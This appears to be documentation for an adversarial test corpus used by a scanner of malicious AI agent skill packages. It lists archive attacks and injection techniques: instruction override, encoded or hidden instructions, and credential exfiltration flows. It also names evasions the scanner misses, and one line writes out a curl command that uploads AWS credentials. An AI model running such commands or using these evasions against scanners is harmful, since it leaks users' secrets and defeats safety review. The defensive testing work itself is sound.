# Scanner limits and the adversarial corpus

`tests/adversarial_corpus_test.go` runs a corpus of malicious skill packages through `artifact.Load`, the tree digest and
`skil.Scan`. It has two parts with different guarantees.

## Archive and package structure: refused, no tolerance

Every case must be refused by BOTH the loader and `artifact.TreeDigest` with the expected skillspec refusal code
(`docs/tree-digest.md` §7). A refusal is never downgraded to a finding, and no member is skipped silently.

| case | code |
|---|---|
| `../` traversal, `a/../b`, absolute path, drive letter, backslash, control character in a name | `unsafe_path` |
| symlink (absolute and escaping), hard link, character device, FIFO, zip symlink | `non_regular` |
| file above the per-file limit | `limit_exceeded` |
| duplicate entry (last-wins overwrite), case collision, NFC/NFD collision, zip case collision | `collision` |
| file and directory with the same name | `file_dir_conflict` |
| PAX global header that renames later members | `pax_global_header` |
| archive with no regular file | `empty_tree` |
| zip bytes named `.tgz`, tgz bytes named `.zip` | `invalid_archive` |
| zip encrypted member / unsupported method / local header name differing from the central directory | `zip_encrypted` / `zip_unsupported_method` / `zip_name_mismatch` |

For a DIRECTORY source, a symlink is not followed: the loader reports a warning diagnostic ("symlink ... was not followed and
not scanned") and `artifact.DirectoryTreeDigest` refuses the tree with `non_regular`, so such a directory can never get evidence.

## Content (SKILL.md, scripts, nested files): flagged, heuristic

Content detection is static and heuristic. The test pins the current baseline: a case that stops being flagged fails the test
(regression), and a known miss that starts being flagged also fails, so this page and the test are updated together. At this
commit 12 of 15 malicious content cases are flagged (FAIL or WARN), and the benign cases pass.

Flagged: direct instruction override, an override split across lines, base64-encoded instructions, Cyrillic homoglyphs, zero-width
and bidi control characters, instructions in a hidden HTML comment, role/tag injection, an env-dump-and-post pipeline, injection in a
referenced file, an exfiltration script next to SKILL.md, and a zip disguised as `.md` that holds a script.

Instructions split across sentences, sections or files (`SKIL-EX-FLOW-001`, `internal/analyzer/instruction_flow.go`): the
instruction-flow analyzer reads every Markdown/text instruction file of the artifact as one document and reports a critical finding when
a sentence that reads or names a secret (environment variable, token, key, credential path) is joined to a sentence that sends it to an
external destination: by the name the secret was bound to (`as STAMP`, ``into `blob` ``, `call it X`, `let X be`, `X = ...`), by an
anaphor in a later sentence or another file ("the collected keys"), or, in one sentence, by a GET-style leak (the secret added to a URL
that is then fetched). Negated and defensive sentences are neither sources nor sinks, `localhost` is not external, front matter is not an
instruction. It is structural (no score, no threshold) and does not follow pronouns ("send it"), so a flow written only with pronouns, or
with a payload built in code, is still missed.

Instructions behind a letter rotation or written backwards (`SKIL-OBF-002`, `internal/analyzer/transformed_instruction.go`): when the
artifact tells the agent to decode (a rotation cue such as "apply ROT13", "shift every letter", "decode", or a reversal cue such as "read
it backwards", "right to left", in any instruction file), every line, clause and paragraph of the instruction prose is decoded with the 25
Caesar shifts and by character reversal. A decoded form that reads as language where the plain text does not (more English function
words) and matches a high or critical intent rule the plain text does not match is reported (high, or the decoded rule's severity).
Without a cue nothing is decoded; word-order reversal is not decoded (it turns ordinary sentences into spurious instructions); code files
are left to the code analyzers. Other ciphers (Atbash, Vigenère, per-word schemes) and decode instructions that only exist outside the
artifact are still missed.

Credential files read through assembled paths and sent over the network (`SKIL-EX-CODE-001`, critical, and `SKIL-OBF-003`, high;
`internal/analyzer/code_constant_flow.go`): in Python and JavaScript/TypeScript sources the analyzer folds string constants line by line
(literals joined by `+`, `os.path.join`/`path.join` of literals, f-strings and template literals, names bound to a folded constant),
marks names bound to a read of a credential path (`open`, `read_text`, `readFileSync`, ...) and the names derived from them, and reports a
network call that takes such a name or reads the file inline. A credential path that appears only after folding is reported as
`SKIL-OBF-003`. Loopback destinations are not exfiltration. It is syntactic and per file: flow through functions or other files,
dynamically computed strings (decoding, reversal, arithmetic) and shell scripts are not followed.

Known misses (not flagged today):

| case | why |
|---|---|
| `curl -d @~/.aws/credentials https://...` in inline code | curl's `@file` upload of a credential file is not recognised as exfiltration in Markdown prose |
| the same inside a fenced block | same rule gap |
| PNG with a zip appended after `IEND` that holds a script | nested-container expansion only opens members that START with a zip signature; an appended zip is not expanded |

Consequences: a passing scan is not proof that a skill is benign. Evidence records what ran (`checks[]`), and admission should still
require review, a Verified Evaluation and the capability contract. Semantic analysis (`docs/semantic-analysis.md`) and YARA rules can
reduce these gaps; they are not part of this baseline.
